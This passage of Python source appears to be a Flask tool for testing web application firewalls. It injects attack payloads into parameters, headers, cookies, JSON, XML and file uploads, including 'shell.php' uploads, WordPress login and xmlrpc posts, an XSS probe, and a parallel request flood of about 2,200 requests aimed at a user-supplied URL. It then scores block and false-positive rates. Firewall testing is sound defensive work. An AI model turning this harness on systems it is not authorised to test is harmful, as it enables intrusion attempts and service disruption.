        sep = "&" if "?" in url else "?"
        url = f"{url}{sep}test={escape_delimiters(encoded_payload, '&+#')}"
    elif injection_point == "url-path":
        url = url.rstrip("/") + "/" + escape_delimiters(encoded_payload, "?#")
    elif injection_point == "header":
        headers["X-Test"] = encoded_payload.encode()
    elif injection_point == "cookie":
        headers["Cookie"] = f"test={encoded_payload}".encode()
    elif injection_point == "json":
        headers["Content-Type"] = "application/json"
        # \\uXXXX is JSON's own escape, so it must not be escaped again
        value = (f'"{encoded_payload}"' if encoding == "unicode"
                 else json.dumps(encoded_payload, ensure_ascii=False))
        body = f'{{"test": {value}}}'.encode()
    elif injection_point == "xml":
        headers["Content-Type"] = "application/xml"
        body = f"<root><test>{escape_xml(encoded_payload)}</test></root>".encode()
    elif injection_point == "file":
        headers["Content-Type"], body = multipart_file("test.txt", "text/plain", encoded_payload)
    else:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        body = f"test={escape_delimiters(encoded_payload, '&+')}"

    return url, headers, body


def build_request(category, payload, encoding, target_url, injection_point, custom_headers):
    shape = REQUEST_SHAPES.get(category)
    base = target_url.rstrip("/")
    headers = dict(custom_headers)
    if shape == "path":
        return base + payload, headers, None, shape
    if shape == "xml-body":
        headers["Content-Type"] = "application/xml"
        return target_url, headers, payload.encode(), shape
    if shape in ("graphql", "json-raw"):
        headers["Content-Type"] = "application/json"
        return target_url, headers, payload.encode(), shape
    if shape == "raw-header":
        name, _, value = payload.partition(":")
        headers[name.strip()] = value.strip().encode()
        return base + "/", headers, None, shape
    if shape == "upload":
        filename = payload if payload in UPLOAD_FILES else "shell.php"
        content_type, content = UPLOAD_FILES.get(payload, ("application/x-php", payload))
        headers["Content-Type"], body = multipart_file(filename, content_type, content)
        return target_url, headers, body, shape
    if shape == "xml":
        headers["Content-Type"] = "text/xml"
        return base + "/xmlrpc.php", headers, payload, shape
    if shape == "form":
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        return base + "/wp-login.php", headers, payload, shape
    if shape == "UA":
        return (*prepare_request(target_url, injection_point, payload,
                                 custom_headers, is_bot_ua=True), shape)
    if (category == "NoSQL Injection" and injection_point == "json"
            and encoding == "plain" and payload.startswith("{")):
        # Operators such as {"$ne": 1} only work as an object, not as a string
        headers["Content-Type"] = "application/json"
        return target_url, headers, f'{{"test": {payload}}}'.encode(), "object"
    return (*prepare_request(target_url, injection_point, encode_payload(payload, encoding),
                             custom_headers, encoding=encoding), encoding)


@app.route("/")
def index():
    return render_template("index.html",
                           categories=ATTACK_PAYLOADS,
                           legit_categories=LEGIT_PAYLOADS,
                           aws_categories=AWS_WAF_PAYLOADS,
                           wp_categories=WP_PAYLOADS,
                           rule_group_map=AWS_RULE_GROUP_MAP)


@app.route("/api/categories")
def get_categories():
    result = {cat: len(payloads) for cat, payloads in ATTACK_PAYLOADS.items()}
    result["__aws__"] = {cat: len(payloads) for cat, payloads in AWS_WAF_PAYLOADS.items()}
    return jsonify(result)


@app.route("/api/test/connection", methods=["POST"])
def test_connection():
    data = request.get_json()
    target_url = data.get("target_url", "")
    timeout = data.get("timeout", 10)

    checks = {}

    # 1. DNS resolution
    try:
        from urllib.parse import urlparse
        import socket
        parsed = urlparse(target_url)
        hostname = parsed.hostname
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        start = time.time()
        ip = socket.gethostbyname(hostname)
        dns_time = int((time.time() - start) * 1000)
        checks["dns"] = {"status": "ok", "ip": ip, "time": dns_time}
    except Exception as e:
        checks["dns"] = {"status": "error", "detail": str(e)}

    # 2. TCP connection
    try:
        import socket
        start = time.time()
        sock = socket.create_connection((hostname, port), timeout=timeout)
        tcp_time = int((time.time() - start) * 1000)
        sock.close()
        checks["tcp"] = {"status": "ok", "port": port, "time": tcp_time}
    except Exception as e:
        checks["tcp"] = {"status": "error", "detail": str(e)}

    # 3. HTTP request (normal, no payload)
    start = time.time()
    try:
        resp = http_requests.get(target_url, timeout=timeout, verify=False,
                                 allow_redirects=True,
                                 headers={"User-Agent": BROWSER_USER_AGENT})
        http_time = int((time.time() - start) * 1000)
        resp_headers = dict(resp.headers)
        server = resp_headers.get("server", resp_headers.get("Server", ""))
        powered_by = resp_headers.get("x-powered-by", resp_headers.get("X-Powered-By", ""))
        waf_headers = {}
        for h in ("x-amzn-waf-action", "x-amz-cf-id", "x-amzn-requestid",
                   "x-cache", "via", "x-amz-cf-pop"):
            val = resp_headers.get(h, resp_headers.get(h.title(), ""))
            if val:
                waf_headers[h] = val
        checks["http"] = {
            "status": "ok",
            "http_status": resp.status_code,
            "time": http_time,
            "server": server,
            "powered_by": powered_by,
            "waf_headers": waf_headers,
            "final_url": resp.url,
            "redirected": resp.url != target_url,
            "content_length": len(resp.content),
        }
    except http_requests.exceptions.SSLError as e:
        http_time = int((time.time() - start) * 1000)
        checks["http"] = {"status": "error", "detail": f"SSL error: {e}", "time": http_time}
    except http_requests.exceptions.Timeout:
        http_time = int((time.time() - start) * 1000)
        checks["http"] = {"status": "error", "detail": "timeout", "time": http_time}
    except Exception as e:
        http_time = int((time.time() - start) * 1000)
        checks["http"] = {"status": "error", "detail": str(e), "time": http_time}

    # 4. WAF detection (send a known-bad request to see if it's blocked)
    try:
        start = time.time()
        waf_resp = http_requests.get(
            target_url,
            params={"test": "<script>alert(1)</script>"},
            timeout=timeout, verify=False, allow_redirects=True,
            headers={"User-Agent": BROWSER_USER_AGENT})
        waf_time = int((time.time() - start) * 1000)
        waf_detected = classify_response(
            waf_resp.status_code, waf_resp.text[:2000], waf_resp.headers)[0] == "blocked"
        checks["waf_probe"] = {
            "status": "ok",
            "http_status": waf_resp.status_code,
            "time": waf_time,
            "waf_detected": waf_detected,
        }
    except Exception as e:
        checks["waf_probe"] = {"status": "error", "detail": str(e)}

    all_ok = all(c.get("status") == "ok" for c in checks.values())
    return jsonify({"ok": all_ok, "checks": checks})


@app.route("/api/test", methods=["POST"])
def run_single_test():
    data = request.get_json()
    target_url = data.get("target_url", "")
    method = data.get("method", "GET")
    payload = data.get("payload", "")
    encoding = data.get("encoding", "plain")
    injection_point = data.get("injection_point", "body-param")
    custom_headers = data.get("custom_headers", {})
    timeout = data.get("timeout", 10)

    encoded_payload = encode_payload(payload, encoding)
    url, headers, body = prepare_request(target_url, injection_point,
                                          encoded_payload, custom_headers,
                                          encoding=encoding)

    result = send_request(url, method, headers, body, timeout)
    return jsonify(result)


@app.route("/api/test/batch", methods=["POST"])
def run_batch_test():
    data = request.get_json()
    target_url = data.get("target_url", "")
    method = data.get("method", "GET")
    categories = data.get("categories", [])
    encodings = data.get("encodings", ["plain"])
    injection_point = data.get("injection_point", "body-param")
    custom_headers = data.get("custom_headers", {})
    delay_ms = data.get("delay", 200)
    timeout = data.get("timeout", 10)
    follow_redirects = data.get("follow_redirects", True)

    all_points = injection_point == "all"
    points = INJECTION_POINTS if all_points else (injection_point,)

    selected_methods = ["GET", "POST"] if method == "all" else [method]

    def methods_for(cat, point):
        # Path probes are always GET; body-bearing requests coerce GET to POST,
        # so they run once. Only no-body points vary GET vs POST.
        shape = REQUEST_SHAPES.get(cat)
        if shape in SHAPE_METHODS:
            return [SHAPE_METHODS[shape]]
        has_body = shape in BODY_SHAPES or (shape is None and point in BODY_POINTS)
        return ["POST"] if has_body else selected_methods

    def send(cat, payload, enc, point, req_method):
        url, headers, body, sent_as = build_request(
            cat, payload, enc, target_url, point, custom_headers)
        return send_request(url, req_method, headers, body, timeout, follow_redirects), sent_as

    baselines = {}

    def send_baseline(cat, point, req_method):
        shape = REQUEST_SHAPES.get(cat, "param")
        return send(cat, BASELINE_PAYLOADS[shape], "plain", point, req_method)[0]

    def judge(key, resp):
        """A block that a harmless request also gets says nothing about the attack."""
        baseline = baselines[key]
        if (resp["status"] == "blocked" == baseline["status"]
                and resp["http_status"] == baseline["http_status"]):
            return {**resp, "status": "error",
                    "detail": f"harmless request also got HTTP {baseline['http_status']}"}
        return resp

    def result_line(index, cat, point, req_method, payload, sent_as, resp):
        return json.dumps({
            "type": "result",
            "index": index,
            "category": cat,
            "payload": payload[:200],
            "encoding": sent_as,
            "injection_point": "" if cat in REQUEST_SHAPES else point,
            "method": req_method,
            "status": resp["status"],
            "http_status": resp["http_status"],
            "time": resp["time"],
            "detail": resp.get("detail", ""),
            "rule_group": AWS_RULE_GROUP_MAP.get(cat, ""),
            "waf_info": resp.get("waf_info", {}),
        }) + "\n"

    def generate():
        # Legitimate requests go first, before the attacks can get this IP banned
        ordered = sorted((c for c in categories if c != "AWS-RateLimit"),
                         key=lambda c: c not in LEGIT_PAYLOADS)

        def encodings_for(cat, point):
            url_decoded = point in URL_ENCODED_POINTS
            # Clients send legitimate values properly encoded, so once is enough
            if cat in LEGIT_PAYLOADS:
                return ["url" if url_decoded else "plain"]
            # Dedicated request shapes ignore the encoding, so send them once
            if cat in REQUEST_SHAPES:
                return ["plain"]
            # A URL-encoded attack is harmless where nothing decodes it
            if all_points and not url_decoded:
                return [e for e in encodings if e not in ("url", "double-url")] or ["plain"]
            return encodings

        jobs = [(cat, point, m, payload, enc)
                for cat in ordered
                for point in (points[:1] if cat in REQUEST_SHAPES else points)
                for m in methods_for(cat, point)
                for payload in ALL_PAYLOADS.get(cat, [])
                for enc in encodings_for(cat, point)]
        rate_limit_count = 0
        if "AWS-RateLimit" in categories:
            rate_limit_count = data.get("rate_limit_count", 2200)

        yield json.dumps({"type": "start", "total": len(jobs) + rate_limit_count}) + "\n"

        senders = {}
        for index, (cat, point, m, payload, enc) in enumerate(jobs, start=1):
            key = (REQUEST_SHAPES.get(cat, point), m)
            if key not in baselines:
                senders[key] = (cat, point, m)
                baseline = baselines[key] = send_baseline(cat, point, m)
                if baseline["status"] == "blocked":
                    yield json.dumps({
                        "type": "warning",
                        "message": f"{key[0]} ({m}): a harmless request is already rejected (HTTP "
                                   f"{baseline['http_status']}), so matching responses are "
                                   "reported as Error.",
                    }) + "\n"
            resp, sent_as = send(cat, payload, enc, point, m)
            yield result_line(index, cat, point, m, payload, sent_as, judge(key, resp))

            if delay_ms > 0:
                time.sleep(delay_ms / 1000.0)

        newly_blocked = [f"{key[0]} ({key[1]})" for key, sender in senders.items()
                         if baselines[key]["status"] == "passed"
                         and send_baseline(*sender)["status"] == "blocked"]
        if newly_blocked:
            yield json.dumps({
                "type": "warning",
                "message": f"{', '.join(newly_blocked)}: harmless requests became blocked during "
                           "the test (IP ban or rate limit?), so the block rate may be overstated.",
            }) + "\n"

        index = len(jobs)
        if rate_limit_count > 0:
            rate_delay = data.get("rate_limit_delay", 50)
            point = points[0]
            rl_method = selected_methods[0]
            key = (point, rl_method)
            if key not in baselines:
                baselines[key] = send_baseline("AWS-RateLimit", point, rl_method)
            url, headers, body = prepare_request(target_url, point, "", custom_headers)
            # Sent in parallel: one at a time is often too slow to exceed the
            # threshold within the WAF's evaluation window.
            with ThreadPoolExecutor(RATE_LIMIT_CONCURRENCY) as pool:
                for sent in range(0, rate_limit_count, RATE_LIMIT_CONCURRENCY):
                    size = min(RATE_LIMIT_CONCURRENCY, rate_limit_count - sent)
                    responses = pool.map(
                        lambda _: send_request(url, rl_method, headers, body,
                                               timeout, follow_redirects),
                        range(size))
                    for i, resp in enumerate(responses, start=sent + 1):
                        index += 1
                        yield result_line(index, "AWS-RateLimit", point, rl_method,
                                          f"Request #{i}", "none", judge(key, resp))
                    if rate_delay > 0:
                        time.sleep(rate_delay / 1000.0)

        yield json.dumps({"type": "done"}) + "\n"

    return Response(generate(), mimetype="application/x-ndjson")


@app.route("/api/report", methods=["POST"])
def generate_report():
    data = request.get_json()
    results = data.get("results", [])

    rule_group_stats = {}
    for r in results:
        rg = r.get("rule_group") or AWS_RULE_GROUP_MAP.get(r.get("category", ""), "Other")
        if rg not in rule_group_stats:
            rule_group_stats[rg] = {"blocked": 0, "passed": 0, "error": 0, "total": 0}
        rule_group_stats[rg]["total"] += 1
        rule_group_stats[rg][r.get("status", "error")] += 1

    total = len(results)
    # Requests sent before the rate limit triggers are not missed attacks
    attacks = [r for r in results if r.get("category") != "AWS-RateLimit"
               and r.get("category") not in LEGIT_PAYLOADS]
    legit = [r for r in results if r.get("category") in LEGIT_PAYLOADS]
    false_positives = [r for r in legit if r.get("status") == "blocked"]
    legit_judged = sum(1 for r in legit if r.get("status") in ("blocked", "passed"))
    blocked = sum(1 for r in attacks if r.get("status") == "blocked")
    passed = sum(1 for r in attacks if r.get("status") == "passed")
    judged = blocked + passed

    report = {
        "summary": {
            "total": total,
            "blocked": blocked,
            "passed": passed,
            "block_rate": round(blocked / judged * 100, 1) if judged > 0 else 0,
            "false_positives": len(false_positives),
            "false_positive_rate": round(len(false_positives) / legit_judged * 100, 1)
                                   if legit_judged > 0 else 0,
        },
        "rule_groups": rule_group_stats,
        "passed_details": [r for r in attacks if r.get("status") == "passed"],
        "false_positive_details": false_positives,
    }
    return jsonify(report)


if __name__ == "__main__":
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    # No authentication: anyone who can reach this port can send attacks from here
    app.run(host="127.0.0.1", port=5000)
